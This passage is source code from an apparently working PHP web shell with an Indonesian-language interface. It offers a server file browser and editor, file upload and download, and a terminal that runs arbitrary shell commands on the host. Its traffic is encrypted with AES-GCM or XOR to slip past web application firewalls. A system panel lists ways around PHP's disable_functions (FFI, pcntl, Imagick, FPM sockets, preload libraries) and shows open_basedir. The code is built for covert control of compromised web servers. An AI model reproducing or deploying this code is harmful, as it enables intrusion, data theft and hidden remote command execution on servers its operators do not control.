          <thead><tr><th>Nama</th><th>Ukuran</th><th>Mode</th><th>Diubah</th><th>Aksi</th></tr></thead>
          <tbody id="rows"></tbody>
        </table>
        <div id="empty" class="empty" hidden>Folder kosong</div>
      </div>
      <div class="statusbar"><span id="statusText">Siap</span><span id="countText"></span></div>
    </section>

    <section class="card side-pane" id="sidePane">
      <div class="side-head">
        <div>
          <div class="term-title" id="sideTitle">Preview / Editor</div>
          <div class="muted mono small" id="sidePath">Pilih file di kiri</div>
        </div>
        <button class="btn primary sm" id="sideSave" type="button" disabled>Simpan</button>
      </div>
      <div class="side-body">
        <div class="side-empty" id="sideEmpty">Pilih file teks di kiri untuk membuka preview / editor di sini. Klik folder untuk masuk.</div>
        <textarea id="sideText" class="side-text" spellcheck="false" autocomplete="off" hidden></textarea>
      </div>
      <div class="side-foot"><span id="sideInfo" class="muted small"></span></div>
    </section>
    </div>

    <section class="card">
      <div class="term-head">
        <div class="term-title"><span class="promptglyph">$</span> Terminal</div>
        <div class="term-meta"><span id="termCwd" class="mono"></span><button class="btn ghost xs" id="btnClear" type="button">clear</button></div>
      </div>
      <div class="term-input">
        <span class="promptglyph">$</span>
        <input id="cmdInput" class="mono" type="text" placeholder="id; hostname; ls -la" autocomplete="off" spellcheck="false">
        <button class="btn primary sm" id="btnRun" type="button">Run</button>
      </div>
      <pre id="termOut" class="term-out"></pre>
      <div class="keybar" id="keybar">
        <span><kbd>F2</kbd>Rename</span>
        <span><kbd>Del</kbd>Hapus</span>
        <span><kbd>Alt</kbd>+<kbd>&uarr;</kbd>Naik</span>
        <span><kbd>Ctrl</kbd>+<kbd>S</kbd>Simpan</span>
        <span><kbd>Ctrl</kbd>+<kbd>&crarr;</kbd>Run</span>
        <span><kbd>Mode</kbd>Panel / Commander</span>
      </div>
    </section>
  </main>
</div>

<dialog id="editorDlg" class="modal">
  <div class="modal-head">
    <div>
      <div class="modal-title" id="edName">Editor</div>
      <div class="muted mono small" id="edPath"></div>
    </div>
    <button class="btn ghost sm" id="edClose" type="button">&#10005;</button>
  </div>
  <textarea id="edText" spellcheck="false" autocomplete="off"></textarea>
  <div class="modal-foot">
    <span id="edInfo" class="muted small"></span>
    <div>
      <button class="btn ghost sm" id="edCancel" type="button">Batal</button>
      <button class="btn primary sm" id="edSave" type="button">Simpan</button>
    </div>
  </div>
</dialog>

<dialog id="sysDlg" class="modal sys-modal">
  <div class="modal-head">
    <div>
      <div class="modal-title">System Information</div>
      <div class="muted mono small" id="sysDlgSub"></div>
    </div>
    <div class="modal-actions">
      <button class="btn ghost sm" id="sysRefresh" type="button">&#8635; Refresh</button>
      <button class="btn ghost sm" id="sysClose" type="button">&#10005;</button>
    </div>
  </div>
  <div class="sys-body" id="sysBody"></div>
</dialog>

<div id="toasts" class="toasts"></div>

<script>
window.BLUE = <?php echo $cfg; ?>;
</script>
<script>
(function () {
  'use strict';
  var B = window.BLUE || {};
  var ENDPOINT = B.self || location.pathname;
  var PAD = (function () {
    var hex = String(B.pad || ''), a = new Uint8Array(hex.length / 2);
    for (var i = 0; i < a.length; i++) a[i] = parseInt(hex.substr(i * 2, 2), 16);
    return a;
  })();
  var TE = new TextEncoder();
  var TD = new TextDecoder();
  var AES_AVAIL = !!(window.crypto && window.crypto.subtle && window.isSecureContext);
  var aesKeyP = null;
  var state = { cwd: B.start || '/', parent: '/', items: [], filter: '', sel: -1 };
  var edPath = '', edOpen = false, sidePath = '';

  var $ = function (id) { return document.getElementById(id); };
  var esc = function (s) {
    return String(s).replace(/[&<>"']/g, function (c) {
      return ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' })[c];
    });
  };
  var ICO = {
    d: '<svg class="fico ico-d" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M3 7a2 2 0 0 1 2-2h5l2 2h7a2 2 0 0 1 2 2v8a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2z"/></svg>',
    f: '<svg class="fico ico-f" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M14 3H6a2 2 0 0 0-2 2v14a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V9z"/><path d="M14 3v6h6"/></svg>',
    l: '<svg class="fico ico-l" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M10 13a5 5 0 0 0 7 0l2-2a5 5 0 0 0-7-7l-1 1"/><path d="M14 11a5 5 0 0 0-7 0l-2 2a5 5 0 0 0 7 7l1-1"/></svg>'
  };

  function b64u(u8) {
    var s = '', CH = 0x8000;
    for (var i = 0; i < u8.length; i += CH) {
      s += String.fromCharCode.apply(null, u8.subarray(i, i + CH));
    }
    return btoa(s).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
  }

  function unb64u(s) {
    s = String(s).replace(/-/g, '+').replace(/_/g, '/');
    while (s.length % 4) s += '=';
    var bin = atob(s), a = new Uint8Array(bin.length);
    for (var i = 0; i < bin.length; i++) a[i] = bin.charCodeAt(i);
    return a;
  }

  function getAesKey() {
    if (!AES_AVAIL) return Promise.reject(new Error('no aes'));
    if (!aesKeyP) {
      aesKeyP = crypto.subtle.importKey('raw', PAD, { name: 'AES-GCM' }, false, ['encrypt', 'decrypt']);
    }
    return aesKeyP;
  }

  async function encryptEnvelope(obj) {
    var pt = TE.encode(JSON.stringify(obj));
    if (AES_AVAIL) {
      try {
        var key = await getAesKey();
        var iv = crypto.getRandomValues(new Uint8Array(12));
        var c = new Uint8Array(await crypto.subtle.encrypt({ name: 'AES-GCM', iv: iv, tagLength: 128 }, key, pt));
        var out = new Uint8Array(12 + c.length); out.set(iv, 0); out.set(c, 12);
        return 'a1.' + b64u(out);
      } catch (e) {}
    }
    var nonce = crypto.getRandomValues(new Uint8Array(8));
    var raw = new Uint8Array(8 + pt.length); raw.set(nonce, 0);
    for (var i = 0; i < pt.length; i++) raw[8 + i] = pt[i] ^ PAD[i % PAD.length];
    return 'x1.' + b64u(raw);
  }

  async function decryptResponse(txt) {
    if (typeof txt === 'string' && txt.slice(0, 3) === 'r2.' && AES_AVAIL) {
      var raw = unb64u(txt.slice(3));
      if (raw.length < 28) throw new Error('Respons pendek');
      var iv = raw.subarray(0, 12), body = raw.subarray(12);
      var key = await getAesKey();
      var pt = new Uint8Array(await crypto.subtle.decrypt({ name: 'AES-GCM', iv: iv, tagLength: 128 }, key, body));
      return TD.decode(pt);
    }
    if (typeof txt === 'string' && txt.slice(0, 3) === 'r1.') {
      var raw2 = unb64u(txt.slice(3));
      if (raw2.length < 9) throw new Error('Respons pendek');
      var ct = raw2.subarray(8), out2 = new Uint8Array(ct.length);
      for (var i = 0; i < ct.length; i++) out2[i] = ct[i] ^ PAD[i % PAD.length];
      return TD.decode(out2);
    }
    return txt;
  }

  async function parseApiText(txt, status) {
    var dec;
    try { dec = await decryptResponse(txt); } catch (e) { throw new Error('Respons tidak bisa didekripsi (HTTP ' + status + ')'); }
    var j;
    try { j = JSON.parse(dec); } catch (e) { throw new Error('Respons tidak valid (HTTP ' + status + ')'); }
    return j;
  }

  async function postBlob(meta, bytes) {
    var nonce = crypto.getRandomValues(new Uint8Array(8));
    var raw = new Uint8Array(8 + bytes.length); raw.set(nonce, 0);
    for (var i = 0; i < bytes.length; i++) raw[8 + i] = bytes[i] ^ PAD[i % PAD.length];
    var fd = new FormData();
    fd.append('m', await encryptEnvelope(meta));
    fd.append('f', new Blob([raw], { type: 'application/octet-stream' }), 'blob.bin');
    var r = await fetch(ENDPOINT, { method: 'POST', credentials: 'same-origin', body: fd });
    if (r.status === 401) { location.reload(); throw new Error('Sesi berakhir'); }
    if (r.status === 403) throw new Error('Diblokir WAF (HTTP 403)');
    var txt = await r.text();
    var j = await parseApiText(txt, r.status);
    if (!j.ok) throw new Error(j.e || 'Upload gagal');
    return j;
  }

  async function saveTextTo(path, text) {
    var bytes = TE.encode(text);
    if (bytes.length > 80000) {
      return await postBlob({ a: 'upload', p: path, mode: '0644' }, bytes);
    }
    return await api('save', { p: path, d: text });
  }

  async function api(a, params) {
    var obj = Object.assign({}, params || {}, { a: a });
    var body = 'd=' + encodeURIComponent(await encryptEnvelope(obj));
    var r = await fetch(ENDPOINT, {
      method: 'POST', credentials: 'same-origin',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: body
    });
    if (r.status === 401) { location.reload(); throw new Error('Sesi berakhir'); }
    if (r.status === 403) throw new Error('Diblokir WAF (HTTP 403)');
    var txt = await r.text();
    var j = await parseApiText(txt, r.status);
    if (!j.ok) throw new Error(j.e || 'Permintaan gagal');
    return j;
  }

  function toast(msg, cls) {
    var el = document.createElement('div');
    el.className = 'toast ' + (cls || '');
    el.textContent = msg;
    $('toasts').appendChild(el);
    setTimeout(function () { el.remove(); }, 3600);
  }

  function setStatus(t) { $('statusText').textContent = t; }

  function ps2(n) { return String(n).padStart(2, '0'); }
  function fmtSize(n) {
    n = Number(n) || 0;
    var u = ['B', 'KB', 'MB', 'GB', 'TB'], i = 0;
    while (n >= 1024 && i < u.length - 1) { n /= 1024; i++; }
    return (i ? n.toFixed(n >= 100 ? 0 : 1) : String(n)) + ' ' + u[i];
  }
  function fmtTime(ts) {
    var d = new Date((Number(ts) || 0) * 1000);
    if (isNaN(d)) return '-';
    return d.getFullYear() + '-' + ps2(d.getMonth() + 1) + '-' + ps2(d.getDate()) + ' ' + ps2(d.getHours()) + ':' + ps2(d.getMinutes());
  }
  function joinPath(dir, name) {
    return (dir === '/' ? '' : String(dir).replace(/\/+$/, '')) + '/' + String(name).replace(/^\/+/, '');
  }

  function openDir(p) {
    state.cwd = p;
    state.filter = '';
    $('filter').value = '';
    refresh();
  }

  function crumbs() {
    var parts = String(state.cwd).split('/').filter(Boolean), arr = [{ n: '/', p: '/' }], acc = '';
    for (var i = 0; i < parts.length; i++) { acc += '/' + parts[i]; arr.push({ n: parts[i], p: acc }); }
    return arr;
  }

  function renderCrumbs() {
    var segs = crumbs(), box = $('crumbs'), html = '';
    for (var i = 0; i < segs.length; i++) {
      if (i) html += '<span class="crumb-sep">/</span>';
      html += '<button class="crumb' + (i === segs.length - 1 ? ' cur' : '') + '" data-crumb="' + i + '" type="button">' + esc(segs[i].n) + '</button>';
    }
    box.innerHTML = html;
    box.querySelectorAll('[data-crumb]').forEach(function (b) {
      b.addEventListener('click', function () { openDir(segs[Number(b.getAttribute('data-crumb'))].p); });
    });
  }

  function filtered() {
    var q = state.filter;
    if (!q) return state.items;
    return state.items.filter(function (it) { return String(it.n).toLowerCase().indexOf(q) !== -1; });
  }

  function renderRows() {
    var list = filtered(), tb = $('rows'), html = '';
    for (var k = 0; k < list.length; k++) {
      var it = list[k], idx = state.items.indexOf(it), isDir = it.t === 'd';
      var acts = isDir
        ? '<button class="btn ghost xs" data-act="open" data-i="' + idx + '" type="button">Buka</button>'
        : '<button class="btn ghost xs" data-act="edit" data-i="' + idx + '" type="button">Edit</button><button class="btn ghost xs" data-act="dl" data-i="' + idx + '" type="button">Download</button>';
      acts += '<button class="btn ghost xs" data-act="ren" data-i="' + idx + '" type="button">Rename</button>';
      acts += '<button class="btn ghost xs" data-act="del" data-i="' + idx + '" type="button">Hapus</button>';
      html += '<tr' + (idx === state.sel ? ' class="sel"' : '') + '>' +
        '<td><div class="name-cell" data-act="' + (isDir ? 'open' : 'edit') + '" data-i="' + idx + '">' + (ICO[it.t] || ICO.f) +
        '<span class="nm' + (isDir ? ' dir' : '') + '">' + esc(it.n) + '</span></div></td>' +
        '<td class="size-cell">' + (isDir ? '&mdash;' : esc(fmtSize(it.s))) + '</td>' +
        '<td class="mode-cell">' + esc(it.m) + '</td>' +
        '<td class="time-cell">' + esc(fmtTime(it.mt)) + '</td>' +
        '<td><div class="actions">' + acts + '</div></td></tr>';
    }
    tb.innerHTML = html;
    $('empty').hidden = list.length > 0;
    $('empty').textContent = state.items.length ? 'Tidak ada yang cocok dengan filter' : 'Folder kosong';
    $('countText').textContent = list.length + ' item';
  }

  async function refresh() {
    setStatus('Memuat daftar...');
    try {
      var j = await api('list', { p: state.cwd });
      state.cwd = j.p; state.parent = j.parent; state.items = j.items || [];
      state.sel = -1;
      renderCrumbs(); renderRows();
      $('termCwd').textContent = state.cwd;
      setStatus('Siap');
    } catch (e) {
      setStatus('Gagal: ' + e.message);
      toast(e.message, 'err');
    }
  }

  async function openEditor(it) {
    var p = joinPath(state.cwd, it.n);
    try {
      var j = await api('read', { p: p });
      if (j.bin) { toast('File biner — gunakan Download', 'err'); return; }
      edPath = j.p; edOpen = true;
      $('edName').textContent = it.n;
      $('edPath').textContent = j.p;
      $('edText').value = j.d || '';
      $('edText').readOnly = false;
      $('edInfo').textContent = fmtSize(j.size) + ' · ' + (j.m || '');
      $('edSave').disabled = false;
      $('editorDlg').showModal();
      $('edText').focus();
      $('edText').setSelectionRange(0, 0);
      $('edText').scrollTop = 0;
    } catch (e) { toast(e.message, 'err'); }
  }

  async function saveEditor() {
    if (!edOpen || !edPath) return;
    $('edSave').disabled = true;
    $('edInfo').textContent = 'Menyimpan...';
    try {
      var j = await saveTextTo(edPath, $('edText').value);
      toast('Tersimpan: ' + fmtSize(j.size), 'ok');
      edOpen = false;
      $('editorDlg').close();
      refresh();
    } catch (e) {
      $('edInfo').textContent = e.message;
      toast(e.message, 'err');
    } finally { $('edSave').disabled = false; }
  }

  var THEMES = ['foundry', 'phosphor', 'paper'];
  var THEME_LABEL = { foundry: 'Foundry', phosphor: 'Phosphor', paper: 'Paper' };

  function applyTheme(t) {
    if (THEMES.indexOf(t) < 0) t = 'foundry';
    document.documentElement.setAttribute('data-theme', t);
    try { localStorage.setItem('bv2_theme', t); } catch (e) {}
    var b = $('btnTheme');
    if (b) b.textContent = 'Tema: ' + THEME_LABEL[t];
  }

  function cycleTheme() {
    var cur = document.documentElement.getAttribute('data-theme') || 'foundry';
    var i = THEMES.indexOf(cur);
    applyTheme(THEMES[(i + 1) % THEMES.length]);
  }

  function isCommander() {
    return document.body.classList.contains('mode-commander');
  }

  function applyMode(mode) {
    var cmd = mode === 'commander';
    document.body.classList.toggle('mode-commander', cmd);
    try { localStorage.setItem('bv2_ui_mode', cmd ? 'commander' : 'panel'); } catch (e) {}
    var b = $('btnMode');
    if (b) b.textContent = cmd ? 'Mode: Commander' : 'Mode: Panel';
    if (!cmd && $('editorDlg').open) $('editorDlg').close();
  }

  function toggleMode() {
    var next = isCommander() ? 'panel' : 'commander';
    applyMode(next);
    if (next === 'commander' && state.sel >= 0) {
      var it = state.items[state.sel];
      if (it && it.t !== 'd') loadSide(it);
    }
  }

  function selectRow(idx) {
    state.sel = idx;
    var rows = document.querySelectorAll('#rows tr');
    for (var i = 0; i < rows.length; i++) rows[i].classList.remove('sel');
    var list = filtered(), it = state.items[idx];
    if (!it) return;
    var pos = list.indexOf(it);
    if (pos >= 0 && rows[pos]) rows[pos].classList.add('sel');
  }

  async function loadSide(it) {
    var p = joinPath(state.cwd, it.n);
    try {
      var j = await api('read', { p: p });
      var pane = $('sidePane');
      pane.classList.remove('has-file');
      $('sideTitle').textContent = it.n;
      $('sidePath').textContent = j.p || p;
      if (j.bin) {
        sidePath = '';
        $('sideText').hidden = true;
        $('sideEmpty').hidden = false;
        $('sideEmpty').textContent = 'File biner — gunakan tombol Download di daftar file.';
        $('sideSave').disabled = true;
        $('sideInfo').textContent = fmtSize(j.size) + ' · ' + (j.m || '');
        return;
      }
      pane.classList.add('has-file');
      sidePath = j.p;
      $('sideEmpty').hidden = true;
      $('sideText').hidden = false;
      $('sideText').readOnly = false;
      $('sideText').value = j.d || '';
      $('sideSave').disabled = false;
      $('sideInfo').textContent = fmtSize(j.size) + ' · ' + (j.m || '');
      $('sideText').focus();
      $('sideText').setSelectionRange(0, 0);
      $('sideText').scrollTop = 0;
    } catch (e) { toast(e.message, 'err'); }
  }

  async function saveSide() {
    if (!sidePath) { toast('Pilih file teks dulu', 'err'); return; }
    $('sideSave').disabled = true;
    try {
      var j = await saveTextTo(sidePath, $('sideText').value);
      $('sideInfo').textContent = fmtSize(j.size) + ' · ' + (j.m || '');
      toast('Tersimpan: ' + fmtSize(j.size), 'ok');
      refresh();
    } catch (e) { toast(e.message, 'err'); }
    finally { $('sideSave').disabled = false; }
  }

  function sysDl(rows) {
    var h = '<dl class="sys-dl">';
    for (var i = 0; i < rows.length; i++) {
      var v = rows[i][1];
      if (v === null || v === undefined || v === '') v = '-';
      h += '<dt>' + esc(rows[i][0]) + '</dt><dd>' + esc(String(v)) + '</dd>';
    }
    return h + '</dl>';
  }

  function renderSysStrip(j) {
    var h = j.host || {}, u = j.user || {}, rt = j.runtime || {}, vec = j.vectors || {}, fs = j.functions || [];
    var off = 0, on = 0;
    for (var i = 0; i < fs.length; i++) { if (fs[i].s === 'off') off++; else if (fs[i].s === 'on') on++; }
    var direct = (vec.direct && vec.direct.length) ? vec.direct.length + '/6 (' + vec.direct.join(', ') + ')' : 'tidak ada';
    var user = (u.name || '-') + (u.uid != null ? ' (' + u.uid + ':' + (u.gid != null ? u.gid : '?') + ')' : '');
    var cells = [
      ['Host', h.hostname || '-', true],
      ['OS', h.os || '-', false],
      ['Kernel', h.kernel || '-', true],
      ['PHP', (h.php || '-') + ' · ' + (h.sapi || '-'), true],
      ['User', user, true],
      ['Group', u.group || '-', false],
      ['open_basedir', rt.open_basedir || 'tidak diset', true],
      ['disable_functions', off + ' off · ' + on + ' on', false],
      ['Runner', direct, true]
    ];
    var html = '';
    for (var k = 0; k < cells.length; k++) {
      html += '<div class="sys-cell"><div class="sys-k">' + esc(cells[k][0]) + '</div><div class="sys-v' + (cells[k][2] ? ' mono' : '') + '" title="' + esc(cells[k][1]) + '">' + esc(cells[k][1]) + '</div></div>';
    }
    $('sysStripGrid').innerHTML = html;
    $('sysSummaryLine').textContent = (h.hostname || '') + ' · ' + (h.kernel || '');
    $('sysDlgSub').textContent = (h.hostname || '') + ' · ' + (h.os || '') + ' · PHP ' + (h.php || '');
  }

  function renderSysModal(j) {
    var h = j.host || {}, u = j.user || {}, rt = j.runtime || {}, d = j.disk || {}, vec = j.vectors || {}, fs = j.functions || [], ex = j.extensions || [];
    var groups = [];
    for (var i = 0; i < (u.groups || []).length; i++) { var g = u.groups[i]; groups.push((g.name || '?') + '(' + g.id + ')'); }
    var html = '';
    html += '<div class="sys-sec"><h3>Host &amp; Kernel</h3>' + sysDl([
      ['Hostname', h.hostname], ['OS', h.os], ['Kernel', h.kernel], ['Kernel build', h.kernel_build], ['Arsitektur', h.arch],
      ['PHP', h.php], ['SAPI', h.sapi], ['Web server', h.server], ['Server addr', (h.server_addr || '') + (h.server_port ? ':' + h.server_port : '')],
      ['Doc root', h.doc_root], ['CWD', h.cwd], ['Script', h.script]
    ]) + '</div>';
    html += '<div class="sys-sec"><h3>User &amp; Group</h3>' + sysDl([
      ['User', u.name], ['UID', u.uid], ['GID', u.gid], ['Group utama', u.group], ['Semua group', groups.join(', ')],
      ['Home', u.dir], ['Shell', u.shell]
    ]) + '</div>';
    html += '<div class="sys-sec"><h3>Runtime &amp; Limit</h3>' + sysDl([
      ['memory_limit', rt.memory_limit], ['max_execution_time', rt.max_execution_time], ['upload_max_filesize', rt.upload_max_filesize],
      ['post_max_size', rt.post_max_size], ['max_file_uploads', rt.max_file_uploads], ['allow_url_fopen', rt.allow_url_fopen],
      ['allow_url_include', rt.allow_url_include], ['open_basedir', rt.open_basedir || '(tidak diset)'], ['disable_functions', rt.disable_functions || '(kosong)'],
      ['disable_classes', rt.disable_classes || '(kosong)'], ['ffi.enable', rt['ffi.enable']], ['sendmail_path', rt.sendmail_path],
      ['session.save_path', rt['session.save_path']], ['extension_dir', rt.extension_dir], ['timezone', rt.timezone]
    ]) + '</div>';
    var total = d.total != null ? fmtSize(d.total) : '-', free = d.free != null ? fmtSize(d.free) : '-';
    html += '<div class="sys-sec"><h3>Disk &amp; Akses</h3>' + sysDl([
      ['Disk total (START_DIR)', total], ['Disk bebas', free], ['CWD writable', d.cwd_writable === 1 ? 'ya' : (d.cwd_writable === 0 ? 'tidak' : '-')],
      ['Direct vector', (vec.direct && vec.direct.length) ? vec.direct.join(', ') : '(tidak ada)'],
      ['pcntl', vec.pcntl ? 'ya' : 'tidak'], ['FFI', vec.ffi || '-'], ['Imagick', vec.imagick ? 'ada' : 'tidak'], ['COM', vec.com ? 'ada' : 'tidak'],
      ['FPM socket', String(vec.fpm_socks != null ? vec.fpm_socks : '-')], ['Preload so', vec.preload_so || '(tidak diset)']
    ]) + '</div>';
    var counts = { on: 0, off: 0, missing: 0 }, byGroup = {};
    for (var k = 0; k < fs.length; k++) {
      var f = fs[k]; if (!counts[f.s]) counts[f.s] = 0; counts[f.s]++;
      (byGroup[f.g] = byGroup[f.g] || []).push(f);
    }
    html += '<div class="sys-sec"><h3>Fungsi PHP — aktif / nonaktif</h3>';
    html += '<div class="fn-summary"><span><span class="fn-chip on">on ' + counts.on + '</span> aktif</span><span><span class="fn-chip off">off ' + counts.off + '</span> di-disable</span><span><span class="fn-chip missing">n/a ' + counts.missing + '</span> tidak tersedia di ekstensi</span></div>';
    html += '<div class="fn-groups">';
    Object.keys(byGroup).forEach(function (g) {
      var arr = byGroup[g], s = '<div><div class="fn-group-title">' + esc(g) + '</div><div class="fn-list">';
      for (var z = 0; z < arr.length; z++) {
        var it = arr[z], lbl = it.s === 'on' ? 'on' : (it.s === 'off' ? 'off' : 'n/a');
        s += '<span class="fn-chip ' + it.s + '" title="' + esc(it.n + ' — ' + (it.s === 'on' ? 'aktif' : (it.s === 'off' ? 'disabled' : 'tidak tersedia'))) + '">' + esc(it.n) + ' <b>' + lbl + '</b></span>';
      }
      s += '</div></div>'; html += s;
    });
    html += '</div></div>';
    if (ex && ex.length) {
      html += '<div class="sys-sec"><h3>Ekstensi PHP (' + ex.length + ')</h3><div class="fn-list">';
      for (var e = 0; e < ex.length; e++) html += '<span class="tag">' + esc(ex[e]) + '</span>';
      html += '</div></div>';
    }
    $('sysBody').innerHTML = html;
  }

  async function loadSysinfo(showModal) {
    try {
      var j = await api('sysinfo');
      renderSysStrip(j); renderSysModal(j);
      if (showModal && !$('sysDlg').open) $('sysDlg').showModal();
    } catch (e) { toast(e.message, 'err'); }
  }

  async function renameItem(it) {
    var nn = prompt('Nama baru untuk "' + it.n + '":', it.n);
    if (!nn || nn === it.n) return;
    try {
      await api('rename', { p: joinPath(state.cwd, it.n), to: joinPath(state.cwd, nn) });
      toast('Rename OK', 'ok'); refresh();
    } catch (e) { toast(e.message, 'err'); }
  }

  async function deleteItem(it) {
    if (!confirm('Hapus "' + it.n + '"? Tindakan ini tidak bisa dibatalkan.')) return;
    try {
      await api('delete', { p: joinPath(state.cwd, it.n) });
      toast('Terhapus', 'ok'); refresh();
    } catch (e) { toast(e.message, 'err'); }
  }

  async function downloadItem(it) {
    try {
      var j = await api('dl_ticket', { p: joinPath(state.cwd, it.n) });
      var a = document.createElement('a');
      a.href = ENDPOINT + '?dl=' + encodeURIComponent(j.t);
      a.rel = 'noopener';
      document.body.appendChild(a); a.click(); a.remove();
    } catch (e) { toast(e.message, 'err'); }
  }

  async function uploadFiles(files) {
    for (var k = 0; k < files.length; k++) {
      var file = files[k];
      try {
        setStatus('Mengenkripsi & upload ' + file.name + '...');
        var buf = new Uint8Array(await file.arrayBuffer());
        var j = await postBlob({ a: 'upload', p: joinPath(state.cwd, file.name), mode: '0644' }, buf);
        toast('Upload OK: ' + file.name + ' (' + fmtSize(j.size) + ')', 'ok');
      } catch (e) { toast('Upload ' + file.name + ': ' + e.message, 'err'); }
    }
    setStatus('Siap'); refresh();
  }

  async function runCmd() {
    var inp = $('cmdInput'), cmd = inp.value.trim();
    if (!cmd) return;
    inp.value = '';
    $('btnRun').disabled = true;
    var out = $('termOut'), prev = out.textContent;
    out.textContent = (prev ? prev + '\n' : '') + '$ ' + cmd + '\n';
    try {
      var j = await api('exec', { c: cmd, p: state.cwd });
      out.textContent += (j.out || '') + '\n[exit ' + j.code + ' · ' + j.method + ']\n';
    } catch (e) {
      out.textContent += 'Error: ' + e.message + '\n';
      toast(e.message, 'err');
    }
    out.scrollTop = out.scrollHeight;
    $('btnRun').disabled = false;
    inp.focus();
  }

  function bind() {
    $('rows').addEventListener('click', function (e) {
      var el = e.target.closest('[data-act]');
      if (!el) return;
      var idx = Number(el.getAttribute('data-i'));
      var it = state.items[idx];
      if (!it) return;
      selectRow(idx);
      var act = el.getAttribute('data-act');
      if (act === 'open') openDir(joinPath(state.cwd, it.n));
      else if (act === 'edit') { if (isCommander()) loadSide(it); else openEditor(it); }
      else if (act === 'dl') downloadItem(it);
      else if (act === 'ren') renameItem(it);
      else if (act === 'del') deleteItem(it);
    });
    $('btnMode').addEventListener('click', toggleMode);
    $('btnTheme').addEventListener('click', cycleTheme);
    $('btnSysDetail').addEventListener('click', function () {
      if (!$('sysDlg').open) $('sysDlg').showModal();
      loadSysinfo(false);
    });
    $('sysRefresh').addEventListener('click', function () { loadSysinfo(false); });
    $('sysClose').addEventListener('click', function () { $('sysDlg').close(); });
    $('sideSave').addEventListener('click', saveSide);
    $('sideText').addEventListener('keydown', function (e) {
      if ((e.ctrlKey || e.metaKey) && (e.key === 's' || e.key === 'S')) { e.preventDefault(); saveSide(); }
    });
    document.addEventListener('keydown', function (e) {
      var t = e.target || {}, tag = String(t.tagName || '').toLowerCase();
      if (tag === 'input' || tag === 'textarea') {
        if (!(e.ctrlKey && e.key === 'Enter')) return;
      }
      if (e.key === 'F2' && state.sel >= 0 && state.items[state.sel]) { e.preventDefault(); renameItem(state.items[state.sel]); return; }
      if (e.key === 'Delete' && state.sel >= 0 && state.items[state.sel]) { e.preventDefault(); deleteItem(state.items[state.sel]); return; }
      if (e.altKey && e.key === 'ArrowUp') { e.preventDefault(); openDir(state.parent || '/'); return; }
      if (e.ctrlKey && e.key === 'Enter') { e.preventDefault(); runCmd(); return; }
    });
    $('btnUp').addEventListener('click', function () { openDir(state.parent || '/'); });
    $('btnRefresh').addEventListener('click', function () { refresh(); });
    $('btnNewFile').addEventListener('click', async function () {
      var name = prompt('Nama file baru:');
      if (!name) return;
      try { await api('save', { p: joinPath(state.cwd, name), d: '' }); toast('File dibuat', 'ok'); refresh(); } catch (e) { toast(e.message, 'err'); }
    });
    $('btnNewDir').addEventListener('click', async function () {
      var name = prompt('Nama folder baru:');
      if (!name) return;
      try { await api('mkdir', { p: joinPath(state.cwd, name) }); toast('Folder dibuat', 'ok'); refresh(); } catch (e) { toast(e.message, 'err'); }
    });
    $('filter').addEventListener('input', function () { state.filter = this.value.trim().toLowerCase(); renderRows(); });
    $('fileInput').addEventListener('change', function () {
      var files = Array.from(this.files || []); this.value = '';
      if (files.length) uploadFiles(files);
    });
    $('btnRun').addEventListener('click', runCmd);
    $('cmdInput').addEventListener('keydown', function (e) { if (e.key === 'Enter') { e.preventDefault(); runCmd(); } });
    $('btnClear').addEventListener('click', function () { $('termOut').textContent = ''; });
    $('btnLogout').addEventListener('click', async function () {
      try { await api('logout'); } catch (e) {}
      location.reload();
    });
    $('edSave').addEventListener('click', saveEditor);
    $('edClose').addEventListener('click', function () { edOpen = false; $('editorDlg').close(); });
    $('edCancel').addEventListener('click', function () { edOpen = false; $('editorDlg').close(); });
    $('editorDlg').addEventListener('close', function () { edOpen = false; });
    $('editorDlg').addEventListener('keydown', function (e) {
      if ((e.ctrlKey || e.metaKey) && (e.key === 's' || e.key === 'S')) { e.preventDefault(); saveEditor(); }
    });
    $('termCwd').textContent = state.cwd = B.start || '/';
    var savedMode = '';
    try { savedMode = localStorage.getItem('bv2_ui_mode') || ''; } catch (e) {}
    applyMode(savedMode === 'commander' ? 'commander' : 'panel');
    var savedTheme = 'foundry';
    try { savedTheme = localStorage.getItem('bv2_theme') || 'foundry'; } catch (e) {}
    applyTheme(savedTheme);
  }

  bind();
  refresh();
  loadSysinfo(false);
})();
</script>
</body>
</html><?php
}

/* ============================== HTTP entry ============================= */

/* loopback internal untuk fallback FastCGI/FPM (tidak lewat envelope) */
if ($_SERVER['REQUEST_METHOD'] === 'GET' && isset($_GET['_ir'])) {
    handle_internal();
}

boot_session();
if (empty($_SESSION['csrf'])) $_SESSION['csrf'] = bin2hex(random_bytes(16));

/* download ticket: GET ?dl=<token> (URL tidak berisi path) */
if (isset($_GET['dl'])) {
    $tok = (string)$_GET['dl'];
    if (!is_auth() || !preg_match('/^[a-f0-9]{32}$/', $tok)) { http_response_code(404); exit('Not found'); }
    $entry = $_SESSION['dl'][$tok] ?? null;
    if (!is_array($entry)) { http_response_code(404); exit('Not found'); }
    unset($_SESSION['dl'][$tok]);
    $p = (string)($entry['p'] ?? '');
    if (($entry['e'] ?? 0) < time() || !is_file($p) || !is_readable($p)) { http_response_code(404); exit('Not found'); }
    $size = @filesize($p);
    session_write_close();
    while (ob_get_level() > 0) @ob_end_clean();
    $fn = str_replace(["\r", "\n", '"'], '', basename($p));
    header('Content-Type: application/octet-stream');
    header('Content-Length: ' . (int)$size);
    header('Content-Disposition: attachment; filename="' . $fn . '"');
    header('X-Content-Type-Options: nosniff');
    header('Cache-Control: no-store');
    @readfile($p);
    exit;
}

/* API POST: form d=<envelope> atau multipart m=<envelope> + f=<blob> */
if ($_SERVER['REQUEST_METHOD'] === 'POST' && (isset($_POST['d']) || isset($_POST['m']))) {
    if (!is_auth() || (time() - (int)($_SESSION['seen'] ?? 0)) > IDLE_TIMEOUT) {
        jout(['ok' => false, 'e' => 'Sesi berakhir'], 401);
    }
    $_SESSION['seen'] = time();
